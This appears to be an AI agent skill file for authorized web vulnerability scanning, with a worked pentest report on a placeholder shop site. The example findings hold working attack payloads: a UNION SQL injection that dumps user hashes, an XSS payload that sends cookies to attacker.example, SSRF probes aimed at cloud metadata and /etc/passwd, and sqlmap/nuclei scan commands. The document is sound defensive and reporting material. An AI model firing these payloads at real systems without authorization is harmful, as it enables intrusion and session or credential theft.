---
name: web-vuln-scanner
description: "Fix-ready web vulnerability report with PoC requests, CVSS vectors, and remediation diffs."
---

# web-vuln-scanner

Turn a target URL (plus scope and authorization) into a **complete, fix-ready web vulnerability report**: severity-ranked findings across the full vuln-class catalog (XSS, SQLi, IDOR, SSRF, open-redirect, CORS, security headers, subdomain takeover, CVEs, TLS), each finding carrying a proof-of-concept request, a CVSS score, and a remediation diff a developer can paste into a PR. Standalone-by-default; consumes `recon-osint` output when present.

> **Tier A — claude-opus-4-6.** Vulnerability assessment is Tier A — findings directly impact security posture, and severity calls must be defensible.

**The job this skill exists to do well:** most web-scan reports are thin because they list tool output verbatim — CVE IDs with no PoC, "potential XSS" with no payload, a severity number with no business reasoning. This skill is opinionated about *depth*: every finding carries a reproducible PoC (curl or HTTP request), a CVSS v3.1 vector decomposed into AV/AC/PR/UI/S/C/I/A, a one-paragraph business-impact statement in plain English, and a remediation **diff** (before/after code or config) — not just "patch it". If the report could have been written without ever sending a request to the actual target, it failed.

---

## When to use / when not to

**Use it** whenever the user wants to know "is this web app safe", needs an OWASP Top 10 audit, asks for an XSS/SQLi/IDOR/SSRF check on a specific URL, wants a pre-launch security pass, or hands you a `recon-osint` output and says "now scan everything". Use it even on casual phrasings — "look for bugs on this site", "any low-hanging fruit", "scan this before we ship".

**Don't use it** for: network/port scanning at the infra layer (→ `recon-osint`), cloud-config audit of AWS/GCP/Azure (→ `cloud-security-auditor`), AI/ML endpoint adversarial testing (→ `algorithm-auditor`), or source-code SAST (→ `code-review-security`). Also do not use it without explicit written authorization for any target you do not own — passive `wafw00f`/header checks are fine; active probes (sqlmap, dalfox, nuclei active templates) require authorization and an in-scope list.

---

## Workflow

**Step 1 — Lock the brief.** Collect: `target`, `scope` (in-scope hosts/paths + explicit out-of-scope), `authorization` (yes/no), `depth`, `classes`. If `authorization: no` → restrict to passive checks (`wafw00f`, header read, TLS read, DNS lookup, public CVE template match against banner — no payloads). If `recon_input` provided, auto-consume `live_hosts.txt` and `subdomains.txt`. Anything missing that can't be safely inferred → ask one batched question, then proceed. Never stall on a missing `depth` — default to `standard`.

**Step 2 — Fingerprint the surface.** Identify WAF (`wafw00f`), server banner, framework, TLS posture, security headers, robots/sitemap, exposed admin paths. This is the map every later probe is targeted against — blind tool-blasting without it produces noisy reports.

**Step 3 — Run class-targeted probes** (one per vuln class in `classes`, see *Vuln-class catalog* below). Each probe is selected to the target's surface — do not run sqlmap against a static site, do not run takeover templates against a single-host target.

**Step 4 — Validate every finding.** No tool output ships unvalidated. Each finding gets a manual PoC — a real curl or HTTP request the developer can re-run — and is marked `confirmed` or `unverified` accordingly. Unverified findings drop to `INFO` unless the reporter can explain why they cannot be confirmed.

**Step 5 — Score and decompose.** Every finding gets CVSS v3.1 with the full vector string (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`), a one-paragraph business-impact statement, and a remediation diff (code, config, or header change — before/after).

**Step 6 — Synthesize the report.** Deduplicate across tools, group by severity, write the executive summary last (it summarizes what the report actually concluded). Produce all sections.

**Step 7 — Quality check.** Run the checklist below. If any line fails, fix it before delivery — never ship a report that fails its own checklist.

---

## Vuln-class catalog (the depth principle)

This skill covers **ten classes**. Each class has a probe, a confirmation method, a CVSS baseline, and a remediation pattern. A report that omits a class without explaining why is incomplete.

### 1. XSS (Reflected · Stored · DOM)
- **Probe:** `dalfox url "https://target.com/search?q=test" -o dalfox_results.txt` for reflected; manual payload-in-input + render check for stored; browser-driver replay for DOM.
- **Confirm:** payload renders as JS in response body OR fires `alert()` in headless browser. "Potentially reflected" without execution is `INFO`, not a finding.
- **CVSS baseline:** reflected `6.1 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N)`; stored `7.4` (no UI required, scope changed); DOM same as reflected unless auth-required.
- **Remediation pattern:** context-aware output encoding (HTML / JS / URL / CSS — distinct), `Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-…'`, framework-native escaping (React `{value}`, not `dangerouslySetInnerHTML`).

### 2. SQL Injection
- **Probe:** `sqlmap -u "https://target.com/page?id=1" --batch --level=2 --risk=1 --output-dir=sqlmap_results/`. **Never** `--level=5 --risk=3` on production — DB corruption risk.
- **Confirm:** sqlmap reports `confirmed` with technique (boolean-blind, time-based, UNION, error-based). Reproduce with a single curl request in the PoC.
- **CVSS baseline:** `9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)` for unauth full-read; drop to `8.8` if auth required; `6.5` if read-only/limited columns.
- **Remediation pattern:** parameterized queries / prepared statements (show the *before* string-concat and the *after* with placeholders), ORM-level binding, principle-of-least-privilege on the DB user.

### 3. IDOR (Insecure Direct Object Reference)
- **Probe:** manual — log in as user A, identify object-id-bearing endpoints (`/api/orders/123`, `/users/456/profile`), replay as user B (or unauthenticated). Burp Repeater / curl with two cookie jars.
- **Confirm:** user B receives user A's data, or can mutate user A's resource. "ID is enumerable" alone is not a finding without a missing-authz check.
- **CVSS baseline:** `8.1 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N)` for full read/write; `6.5` for read-only.
- **Remediation pattern:** authorization check at the resource layer (`if order.user_id != request.user.id: raise Forbidden`), not in middleware; UUIDs over sequential IDs as defense-in-depth, never as the sole control.

### 4. SSRF (Server-Side Request Forgery)
- **Probe:** any endpoint that takes a URL parameter (`?url=`, `?image=`, webhook configs, OAuth callbacks). Test payloads: `http://127.0.0.1:80`, `http://169.254.169.254/latest/meta-data/` (AWS IMDS), `file:///etc/passwd`, `gopher://` (advanced).
- **Confirm:** response leaks internal data, or out-of-band beacon (Burp Collaborator / interactsh) fires from server IP.
- **CVSS baseline:** `9.8` if IMDS reachable (cloud creds exfil); `8.6` if internal services reachable; `5.3` if blind-only / no exfil.
- **Remediation pattern:** allow-list of permitted hosts (not deny-list), DNS resolution + IP check **before** request (block RFC1918 / 169.254 / 127/8), disable URL schemes other than `http`/`https`, IMDSv2 with hop-limit=1.

### 5. Open Redirect
- **Probe:** every redirect parameter (`?next=`, `?return=`, `?redirect_uri=`, `?url=`). Payloads: `https://attacker.example/`, `//attacker.example`, `/\\attacker.example`.
- **Confirm:** server issues `Location: https://attacker.example/...` for an unrelated host.
- **CVSS baseline:** `6.1 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N)` — primary impact is phishing trust; rises to `7.5` if used to bypass OAuth `redirect_uri` validation.
- **Remediation pattern:** allow-list of relative paths only, or full-URL match against an allow-list of hostnames; never reflect `Location` from user input verbatim.

### 6. CORS Misconfiguration
- **Probe:** request with `Origin: https://attacker.example`; observe `Access-Control-Allow-Origin` reflection and `Access-Control-Allow-Credentials: true`.
- **Confirm:** `ACAO` reflects arbitrary origin **and** `ACAC: true` is set — the combination is the bug, either alone is `INFO`.
- **CVSS baseline:** `8.8` on auth-bearing endpoints (cross-origin read of session data); `5.3` on public-data endpoints.
- **Remediation pattern:** explicit allow-list of origins, never `*` with credentials, never reflect `Origin` without check; for public APIs `ACAO: *` with `ACAC: false` is fine.

### 7. Security Headers
- **Probe:** `curl -I https://target.com/` plus check for `Content-Security-Policy`, `Strict-Transport-Security`, `X-Frame-Options` / `frame-ancestors`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Permissions-Policy`.
- **Confirm:** header absent or weakly configured (e.g. `CSP: default-src *`).
- **CVSS baseline:** typically `INFO` to `LOW` on their own; promote to `MEDIUM` when chained (missing CSP + reflected XSS finding = MEDIUM upgrade).
- **Remediation pattern:** ship a hardened header baseline (give the exact recommended header values in the report), preferably set at the edge / reverse-proxy layer.

### 8. Subdomain Takeover
- **Probe:** `nuclei -l subdomains.txt -t takeovers/ -o takeover_results.txt`; cross-reference DNS CNAMEs pointing to dangling cloud resources (S3, Heroku, Azure, GitHub Pages, Fastly).
- **Confirm:** dangling CNAME + ability to register the target resource on the cloud platform.
- **CVSS baseline:** `8.1` — full subdomain hijack enables cookie theft, phishing, and bypass of host-bound auth.
- **Remediation pattern:** remove dangling DNS record, OR claim the cloud resource, OR pin to a known-owned resource; add CI check to flag CNAMEs to deprovisioned resources.

### 9. Known CVEs (Outdated Components)
- **Probe:** `nuclei -l live_hosts.txt -t cves/ -t vulnerabilities/ -t exposures/ -severity critical,high,medium -o nuclei_results.txt`. Run `nuclei -update-templates` **before** every engagement.
- **Confirm:** version-banner match + nuclei template confirmed (template-confirmed) vs. version-only (unverified — drop one severity tier).
- **CVSS baseline:** use the NVD-published CVSS for the CVE; do not re-score.
- **Remediation pattern:** version upgrade to the patched release (give the exact version), or vendor mitigation if upgrade blocked.

### 10. TLS / Cryptographic Failures
- **Probe:** `testssl.sh --json testssl_results.json https://target.com`.
- **Confirm:** weak cipher offered (RC4, 3DES, NULL), TLS 1.0/1.1 enabled, expired/self-signed cert, missing OCSP stapling, vulnerable to known issues (Heartbleed, ROBOT, etc.).
- **CVSS baseline:** TLS 1.0 enabled `5.3`; weak cipher accepted `5.9`; expired cert `7.4`; known protocol vuln per its CVSS.
- **Remediation pattern:** TLS 1.2+ only, modern cipher suite (Mozilla "intermediate" or "modern" profile), HSTS with `max-age=31536000; includeSubDomains; preload`, OCSP stapling on.

---

## Scan-depth router

| Context | Depth | Probes run | Time budget |
|---|---|---|---|
| Recon output available, `authorization: yes` | deep | All 10 classes, all tools, manual IDOR/SSRF | 60 min |
| Single URL, `authorization: yes` | standard | Classes 1, 2, 5, 6, 7, 9, 10 (skip IDOR/SSRF without endpoint enumeration) | 15 min |
| `depth: quick` | quick | nuclei + wafw00f + header read + TLS read only | 5 min |
| `authorization: no` | passive | wafw00f, header read, TLS read, DNS, banner-CVE match only — **no payloads** | 3 min |

---

## Output format

Always deliver all six sections, in this order. Never deliver an outline in place of the full report. Never ship a finding without PoC + CVSS + remediation diff.

```
## WEB VULNERABILITY REPORT — [target]

### 1. SCOPE
Target · In-scope hosts/paths · Out-of-scope (explicit) · Authorization (yes/no, reference) · Depth · Classes covered · Scan window (start/end UTC) · Scanner identity (IP/UA)

### 2. EXECUTIVE SUMMARY
2-4 sentences in plain English. Lead with the worst finding, the business impact, and the recommended next 24-hour action. Written LAST, after findings.
Counts: Critical N · High N · Medium N · Low N · Info N

### 3. FINDINGS
For each finding, in order Critical → Info:
  - ID: FIND-NNN
  - Title: short concrete name
  - Class: [XSS | SQLi | IDOR | SSRF | OpenRedirect | CORS | Headers | Takeover | CVE | TLS]
  - Severity: CRITICAL | HIGH | MEDIUM | LOW | INFO
  - CVSS v3.1: 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)
  - Status: confirmed | unverified
  - Affected: URL or endpoint
  - Proof of concept: full curl or HTTP request + abbreviated response
  - Business impact: 2-3 sentences in plain English
  - Remediation diff:
      BEFORE:
        [vulnerable code/config snippet]
      AFTER:
        [fixed code/config snippet]
  - References: CVE / OWASP / CWE links

### 4. REMEDIATION PRIORITY
Numbered list, 24h / 1-week / sprint buckets, each item naming the FIND-NNN it closes.

### 5. RAW EVIDENCE INDEX
Tool · Output file · Findings derived

### 6. QUALITY CHECK
[the checklist below, each line ticked or fixed]
```

---

## Worked example

**Input:** *"scan https://juice-shop.example.com for OWASP top 10 — XSS, SQLi, IDOR, SSRF, open redirect, CORS, headers — give me a fix-ready report"* — target: `https://juice-shop.example.com`, scope: `*.juice-shop.example.com`, authorization: yes (engagement #JS-2026-Q2-PT-014), depth: deep, classes: [xss, sqli, idor, ssrf, open-redirect, cors, headers, takeover, cve, tls].

## WEB VULNERABILITY REPORT — juice-shop.example.com

### 1. SCOPE
Target: `https://juice-shop.example.com` · In-scope: `*.juice-shop.example.com` · Out-of-scope: `payments.juice-shop.example.com` (PCI-isolated, separate engagement) · Authorization: YES — engagement #JS-2026-Q2-PT-014, signed 2026-05-12 · Depth: deep · Classes: all 10 · Scan window: 2026-05-15 14:00–14:52 UTC · Scanner: 203.0.113.45 / `Mozilla/5.0 (compatible; pentest-2026-Q2)`

### 2. EXECUTIVE SUMMARY
Five exploitable findings, three of them critical-severity unauthenticated. The most urgent: a confirmed blind SQL injection at `/rest/products/search` allows full database read by any internet user. A stored XSS in the product-review feature lets one attacker run JavaScript in every customer's browser. The S3 bucket behind `cdn.juice-shop.example.com` has a dangling CNAME claimable by anyone. **Recommended next 24 hours:** patch the SQLi (parameterized query — one-line fix shown in FIND-001), claim or remove the dangling DNS record, and rotate any session cookies in case of historical exfil.
Counts: Critical 2 · High 2 · Medium 2 · Low 2 · Info 3

### 3. FINDINGS

**FIND-001 — Blind SQL injection in product search**
- Class: SQLi · Severity: CRITICAL · CVSS v3.1: **9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)** · Status: confirmed
- Affected: `GET https://juice-shop.example.com/rest/products/search?q=...`
- Proof of concept:
  ```http
  GET /rest/products/search?q=apple')) UNION SELECT id,email,password,role,'x','x','x','x' FROM users-- - HTTP/1.1
  Host: juice-shop.example.com
  ```
  Response (abbreviated): `[{"id":1,"name":"admin@juice-shop.example.com","description":"$2a$10$..bcrypt..","price":"admin",...}]` — sqlmap technique: `UNION query (8 columns)`, confirmed.
- Business impact: Any internet user can read the entire user table, including bcrypt password hashes (offline-crackable for weak passwords) and admin emails. With session-fixation or token-stealing, full account takeover follows. Customer PII exposure triggers GDPR Art. 33 72-hour breach notification.
- Remediation diff:
  ```diff
  // routes/search.js
  - const q = `SELECT * FROM Products WHERE name LIKE '%${req.query.q}%' OR description LIKE '%${req.query.q}%'`;
  - db.all(q, (err, rows) => res.json(rows));
  + db.all(
  +   "SELECT id, name, description, price FROM Products WHERE name LIKE ? OR description LIKE ?",
  +   [`%${req.query.q}%`, `%${req.query.q}%`],
  +   (err, rows) => res.json(rows)
  + );
  ```
  Also: drop `SELECT *` to an explicit allow-list of columns (defense-in-depth).
- References: CWE-89, OWASP A03:2021, https://owasp.org/Top10/A03_2021-Injection/

**FIND-002 — Stored XSS in product reviews**
- Class: XSS (stored) · Severity: CRITICAL · CVSS v3.1: **9.0 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:L)** · Status: confirmed
- Affected: `POST https://juice-shop.example.com/api/Reviews` → renders unescaped on `GET /#/product/1`.
- Proof of concept:
  ```http
  POST /api/Reviews HTTP/1.1
  Authorization: Bearer <attacker-jwt>
  Content-Type: application/json

  {"product":1,"message":"<img src=x onerror=fetch('https://attacker.example/'+document.cookie)>"}
  ```
  Visiting `/#/product/1` in a logged-in victim browser fires the request; `document.cookie` exfiltrated.
- Business impact: Any reviewer can inject script that runs in every visitor's authenticated session. Combined with FIND-005 (no `HttpOnly` on session cookie), attacker harvests session tokens at scale. Mass account takeover and reputation damage.
- Remediation diff:
  ```diff
  // frontend/src/app/product/product-review.component.html
  - <div [innerHTML]="review.message"></div>
  + <div>{{ review.message }}</div>
  ```
  Server-side also: enforce length + allow-list of unicode chars. Ship CSP `default-src 'self'; script-src 'self'` (currently absent — see FIND-006).
- References: CWE-79, OWASP A03:2021

**FIND-003 — Subdomain takeover (dangling S3 CNAME)**
- Class: Takeover · Severity: HIGH · CVSS v3.1: **8.1 (AV:N/AC:H/PR:N/UI:N/S:C/C:H/I:H/A:N)** · Status: confirmed
- Affected: `cdn.juice-shop.example.com` → CNAME `juice-shop-cdn-old.s3.amazonaws.com` (bucket does not exist).
- Proof of concept:
  ```bash
  $ dig +short cdn.juice-shop.example.com CNAME
  juice-shop-cdn-old.s3.amazonaws.com.
  $ aws s3api head-bucket --bucket juice-shop-cdn-old
  404 — bucket does not exist (claimable)
  ```
  Anyone with an AWS account can create the bucket, host arbitrary JS at `https://cdn.juice-shop.example.com/`, and — combined with FIND-002 / FIND-006 (no CSP) — serve script under the legitimate origin.
- Business impact: Full hijack of a same-origin-trusted subdomain. Cookie scope, OAuth `redirect_uri` allow-lists, and any `Access-Control-Allow-Origin: https://*.juice-shop.example.com` rule all break.
- Remediation diff:
  Option A (preferred): remove the DNS record.
  ```diff
  ; route53.zone
  - cdn 300 IN CNAME juice-shop-cdn-old.s3.amazonaws.com.
  ```
  Option B: claim `juice-shop-cdn-old` in your own AWS account and lock the bucket policy down (deny all reads, no website hosting).
  Process: add a CI job that diffs DNS CNAMEs against owned cloud-resource inventory weekly.
- References: CWE-350, https://github.com/EdOverflow/can-i-take-over-xyz

**FIND-004 — IDOR on order history**
- Class: IDOR · Severity: HIGH · CVSS v3.1: **8.1 (AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N)** · Status: confirmed
- Affected: `GET https://juice-shop.example.com/rest/order-history/{orderId}`
- Proof of concept:
  ```http
  # Logged in as user B (id=42), request order belonging to user A (id=1, order 17)
  GET /rest/order-history/17 HTTP/1.1
  Authorization: Bearer <user-B-jwt>
  ```
  Response: full contents of user A's order, including shipping address and last-4 card digits.
- Business impact: Any authenticated user can read any other user's orders by enumerating integer IDs (1..N). PII + partial payment data leak.
- Remediation diff:
  ```diff
  // routes/orderHistory.js
  + const order = await Order.findByPk(req.params.orderId);
  + if (!order || order.userId !== req.user.id) {
  +   return res.status(404).json({error: 'not found'});  // 404 not 403 to avoid existence oracle
  + }
  - res.json(await Order.findByPk(req.params.orderId));
  + res.json(order);
  ```
  Apply the same pattern to every `:id` route under `/rest/`. Sweep with a per-route authz test in CI.
- References: CWE-639, OWASP A01:2021

**FIND-005 — Session cookie missing HttpOnly + Secure + SameSite**
- Class: Headers · Severity: MEDIUM · CVSS v3.1: **6.5 (AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N)** · Status: confirmed
- Affected: `Set-Cookie: token=...` on all auth responses.
- Proof of concept:
  ```http
  HTTP/1.1 200 OK
  Set-Cookie: token=eyJhbGciOi...; Path=/
  ```
  (No `HttpOnly`, no `Secure`, no `SameSite`.)
- Business impact: Promotes FIND-002 (stored XSS) from "can run JS" to "can steal sessions at scale". Promotes CSRF risk (no SameSite). Cookie sent over plaintext if any link redirects to HTTP.
- Remediation diff:
  ```diff
  // server.js
  - res.cookie('token', jwt, { path: '/' });
  + res.cookie('token', jwt, {
  +   path: '/',
  +   httpOnly: true,
  +   secure: true,
  +   sameSite: 'lax',   // 'strict' if no third-party flows
  + });
  ```
- References: CWE-1004, https://owasp.org/www-community/HttpOnly

**FIND-006 — Missing security headers (CSP, HSTS, X-Frame-Options)**
- Class: Headers · Severity: MEDIUM · CVSS v3.1: **5.4 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N)** · Status: confirmed
- Affected: all responses from `https://juice-shop.example.com/`.
- Proof of concept: `curl -I https://juice-shop.example.com/` returns no `Content-Security-Policy`, no `Strict-Transport-Security`, no `X-Frame-Options`, no `Referrer-Policy`.
- Business impact: No CSP means FIND-002 cannot be mitigated by browser. No HSTS means downgrade attacks possible. No `X-Frame-Options` means clickjacking on auth flows.
- Remediation diff (nginx example):
  ```diff
  # /etc/nginx/sites-available/juice-shop
  + add_header Content-Security-Policy "default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'self'" always;
  + add_header Strict-Transport-Security "max-age=31536000; includeSubDomains; preload" always;
  + add_header X-Content-Type-Options "nosniff" always;
  + add_header Referrer-Policy "strict-origin-when-cross-origin" always;
  + add_header Permissions-Policy "camera=(), microphone=(), geolocation=()" always;
  ```
- References: https://owasp.org/www-project-secure-headers/

**FIND-007 — Open redirect on `/redirect?to=`**
- Class: OpenRedirect · Severity: LOW · CVSS v3.1: **4.7 (AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:N/A:N)** · Status: confirmed
- Affected: `GET https://juice-shop.example.com/redirect?to=<arbitrary>`
- Proof of concept: `curl -I "https://juice-shop.example.com/redirect?to=https://attacker.example/login"` → `HTTP/1.1 302 Found` / `Location: https://attacker.example/login`.
- Business impact: Phishing vector — attacker links carrying the legitimate domain redirect victims to a credential-harvest page.
- Remediation diff:
  ```diff
  // routes/redirect.js
  + const ALLOW = new Set(['/', '/home', '/products', '/cart']);
  + const to = req.query.to || '/';
  + if (!ALLOW.has(to) && !to.startsWith('/')) {  // also reject //evil and /\evil
  +   return res.redirect('/');
  + }
  + res.redirect(to);
  - res.redirect(req.query.to);
  ```
- References: CWE-601

**FIND-008 — TLS 1.0/1.1 enabled**
- Class: TLS · Severity: LOW · CVSS v3.1: **5.3 (AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:L/A:N)** · Status: confirmed
- Affected: `juice-shop.example.com:443`
- Proof of concept: `testssl.sh https://juice-shop.example.com/` reports `TLS 1.0 offered (deprecated)`, `TLS 1.1 offered (deprecated)`, `TLS_RSA_WITH_3DES_EDE_CBC_SHA: offered`.
- Business impact: PCI-DSS non-compliance, downgrade vectors against modern clients.
- Remediation diff (nginx):
  ```diff
  - ssl_protocols TLSv1 TLSv1.1 TLSv1.2 TLSv1.3;
  + ssl_protocols TLSv1.2 TLSv1.3;
  + ssl_ciphers 'ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305';
  + ssl_prefer_server_ciphers off;
  ```
- References: PCI-DSS 4.0 §4.2.1, https://wiki.mozilla.org/Security/Server_Side_TLS

**FIND-009 — CORS reflects arbitrary origin (credentials NOT enabled)** · INFO
- Class: CORS · Severity: INFO · CVSS v3.1: **3.7** · Status: confirmed
- `Origin: https://attacker.example` → `Access-Control-Allow-Origin: https://attacker.example`, but `Access-Control-Allow-Credentials` absent. No exploitable read of auth-bearing data — recorded for hygiene.
- Remediation: switch to explicit allow-list anyway; if `ACAC: true` is ever added later this becomes CRITICAL overnight.

**FIND-010 — WAF: none detected** · INFO
- `wafw00f https://juice-shop.example.com/` → no WAF fingerprinted. Informational — not a vulnerability, but defense-in-depth gap given FIND-001/002. Recommend Cloudflare/AWS-WAF in front of origin.

**FIND-011 — Server banner exposes exact framework version** · INFO
- `Server: Express 4.17.1`. Informational; combined with CVE intel could accelerate targeted exploitation. Strip banners at edge.

### 4. REMEDIATION PRIORITY

**Within 24 hours (P0 — exploit chain stops production traffic):**
1. **FIND-001** (Blind SQLi) — apply the parameterized query diff and deploy. One-line code fix, low regression risk.
2. **FIND-003** (Subdomain takeover) — remove the dangling `cdn.juice-shop.example.com` CNAME (DNS-only change, no deploy).
3. **FIND-002** (Stored XSS) — patch the Angular template (`[innerHTML]` → `{{ }}`), invalidate all session tokens.

**Within 1 week (P1):**
4. **FIND-004** (IDOR on orders) — add the `order.userId === req.user.id` guard, then sweep the rest of `/rest/:id` routes.
5. **FIND-005** (cookie flags) — set `HttpOnly`/`Secure`/`SameSite`. Force re-login on rollout.
6. **FIND-006** (security headers) — ship the nginx header block (CSP can roll out in `Content-Security-Policy-Report-Only` first if regression risk is a concern).

**Within current sprint (P2):**
7. **FIND-007** (open redirect), **FIND-008** (TLS), **FIND-009/010/011** (hygiene).

**Process (next quarter):** add a CI security gate that runs nuclei against staging on every deploy, plus a weekly DNS CNAME sanity scan.

### 5. RAW EVIDENCE INDEX

| Tool | Output file | Derived findings |
|---|---|---|
| wafw00f | `wafw00f.txt` | FIND-010 |
| nuclei (cves/, vulnerabilities/, exposures/, takeovers/) | `nuclei_results.txt`, `takeover_results.txt` | FIND-003, FIND-011 |
| testssl.sh | `testssl_results.json` | FIND-008 |
| sqlmap | `sqlmap_results/log` | FIND-001 |
| dalfox | `dalfox_results.txt` | (reflected XSS surface scan — no findings beyond FIND-002 stored) |
| manual (Burp Repeater) | `manual_notes.md` | FIND-002, FIND-004, FIND-005, FIND-007, FIND-009 |
| curl | `curl_headers.txt` | FIND-006, FIND-011 |

### 6. QUALITY CHECK
- Scope, authorization reference, and out-of-scope hosts all stated ✅
- Every finding has a PoC (real curl/HTTP request, not just a tool name) ✅
- Every finding has a CVSS v3.1 vector string, not just a number ✅
- Every finding has a remediation diff (before/after), not just "patch it" ✅
- "Confirmed" vs "unverified" status set on every finding ✅
- Executive summary leads with worst finding and 24-hour action ✅
- Remediation priority is bucketed by 24h / 1-week / sprint ✅
- Each evidence file is named and traceable to its findings ✅

---

## Anti-patterns (garbage ledger)

| Failure | Cause | Fix |
|---|---|---|
| Output is an outline, not a full report | Skill stopped at the structural pass | Step 7 forbids shipping an outline — produce all 6 sections fully written, every finding fully populated |
| Findings without PoC ("potential XSS at /search") | Tool output copied verbatim | Every finding gets a reproducible curl or HTTP request, or it drops to INFO |
| CVSS scores without vector string | Number-only severity | Always include the full `AV:_/AC:_/PR:_/UI:_/S:_/C:_/I:_/A:_` vector — that's how a reviewer audits the call |
| Remediation says "patch it" | Generic advice | Every finding gets a before/after diff — code, config, or header text — paste-ready |
| SQLmap at `--level=5 --risk=3` on production | Default-aggression blast | Production caps at `--level=2 --risk=1`; aggressive levels lab-only |
| WAF bypass without authorization | Scope escalation | Passive `wafw00f` always OK; active bypass needs explicit pen-test agreement and in-scope list |
| XSS reported as "potential" | Unconfirmed finding shipped at MEDIUM | Dalfox/browser must confirm execution; unconfirmed = INFO unless explained |
| CVE scan misses recent vulns | Stale nuclei templates | `nuclei -update-templates` before every engagement, logged in SCOPE section |
| Header-only findings inflated to HIGH | Severity inflation | Headers default INFO/LOW; promote only when chained with a confirmed exploit finding |
| Scanner runs against out-of-scope host | Scope drift | Lock scope in Step 1; every probe re-checks target against in-scope list before firing |
| Report leaks PoC payloads in customer data | PII in evidence | Redact real user data in PoC responses; mark `[REDACTED]` where present |

---

## Quality check

- Scope section names every in-scope and out-of-scope host plus authorization reference
- Every finding includes: ID, class, severity, CVSS v3.1 vector, confirmed/unverified status, affected URL, PoC request, business impact, remediation diff, references
- Remediation priority is bucketed by 24h / 1-week / sprint with each item naming the FIND-NNN it closes
- Executive summary written LAST and leads with the worst exploitable finding
- Every tool output is referenced in the Raw Evidence Index
- No finding ships with "potential" — confirmed or dropped to INFO
- CVSS scores defensible — vector string included, not just the number

---

## Integration

**Standalone** — produces a complete report alone. Optionally:
- Fed by `recon-osint` (S.11): auto-consume `live_hosts.txt` + `subdomains.txt` as target list.
- Feeds into `cloud-security-auditor` (S.13) when cloud-hosted assets are detected (SSRF→IMDS finding, S3 takeover, exposed cloud-metadata endpoints).
- Feeds into `algorithm-auditor` (S.10) for any AI/ML inference endpoints discovered during enumeration.
- Findings can be pushed to issue trackers via `gh-issue-create` / `jira-ticket-create` — one issue per FIND-NNN, body = the finding block verbatim.
